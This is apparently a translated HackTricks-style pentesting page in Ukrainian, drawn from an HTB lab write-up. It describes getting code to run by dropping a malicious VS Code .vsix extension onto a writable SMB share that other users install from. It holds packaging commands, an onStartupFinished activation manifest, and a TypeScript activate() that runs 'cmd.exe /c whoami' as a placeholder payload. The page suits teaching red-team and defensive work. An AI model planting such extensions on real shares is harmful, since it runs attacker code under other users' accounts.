# <span class="translation-source-anchor" id="vs-code-extension-drop-share-execution"></span>Виконання через SMB-ресурс для скидання файлів за допомогою розширень VS Code

{{#include ../banners/hacktricks-training.md}}

Розширення VS Code і розширення Visual Studio VSSDK використовують пакування `.vsix`, але мають різні маніфести й середовища виконання. SMB-ресурс для скидання файлів, доступний для запису, стає шляхом до виконання **лише якщо** інший користувач або завдання розгортання встановлює пакети з нього у VS Code. Тоді функція розширення `activate()` запускається в хості розширень із привілеями цього користувача. Саме записування файлу `.vsix` на спільний ресурс не запускає його.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="package-and-activation-workflow"></span>Робочий процес пакування й активації

Спочатку підтвердьте версію VS Code, яка споживатиме розширення, і те, що спільний ресурс справді синхронізується або встановлюється. Створіть розширення TypeScript і помістіть потрібну дію Node.js у `activate()`. Використовуйте подію активації, яка спрацьовує без вибраної користувачем команди, наприклад `onStartupFinished`, а потім скомпілюйте й запакуйте розширення. `engines.vscode` — це **обмеження сумісності середовища виконання**; узгодження `@types/vscode` із версією цільового API — це міра сумісності під час збирання, а не вимога для встановлення.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
npx --package yo --package generator-code -- yo code
npm install --save-dev @types/vscode@^1.118.0
npm install -g @vscode/vsce
vsce package
code --install-extension ./example-0.0.1.vsix   # Test locally before delivery
```

Для редактора, у якому запущено VS Code 1.118, відповідними полями `package.json` є:<sup>[[1]](#references)[[2]](#references)</sup>

```json
{
  "activationEvents": ["onStartupFinished"],
  "engines": { "vscode": "^1.118.0" },
  "devDependencies": { "@types/vscode": "^1.118.0" }
}
```

Мінімальна перевірка `activate()` може виконати команду та записати її вивід у журнал із хоста розширень. Замінюйте тестову дію лише після перевірки, що пакет активовано в очікуваному обліковому записі/сеансі. Подія `onStartupFinished` запускається після старту, тому вона не є доказом виконання, доки редактор фактично не запуститься, а розширення не буде встановлено й увімкнено.<sup>[[1]](#references)[[2]](#references)</sup>

```typescript
import { execFile } from 'node:child_process';
export function activate() {
  execFile('cmd.exe', ['/c', 'whoami'], (_err, stdout) => {
    console.log(stdout);
  });
}
export function deactivate() {}
```

Зловмисник із правом запису до спільного ресурсу для скидання файлів може завантажити перевірений пакет і чекати, доки завдання його використає. У прикладі Checkpoint доступ до спільного ресурсу відновленого облікового запису надавав це право на запис; початковий обліковий запис із низькими привілеями міг лише читати дані зі спільного ресурсу. Не змішуйте ці дві передумови. Для розширень **Visual Studio** скористайтеся окремим розділом [Зловживання розширеннями Visual Studio VSIX](visual-studio-vsix-extension-abuse.md), а не цим сценарієм для VS Code.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [0xdf - HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [2] [VS Code - Події активації](https://code.visualstudio.com/api/references/activation-events)
- [3] [VS Code - Публікація розширень](https://code.visualstudio.com/api/working-with-extensions/publishing-extension)
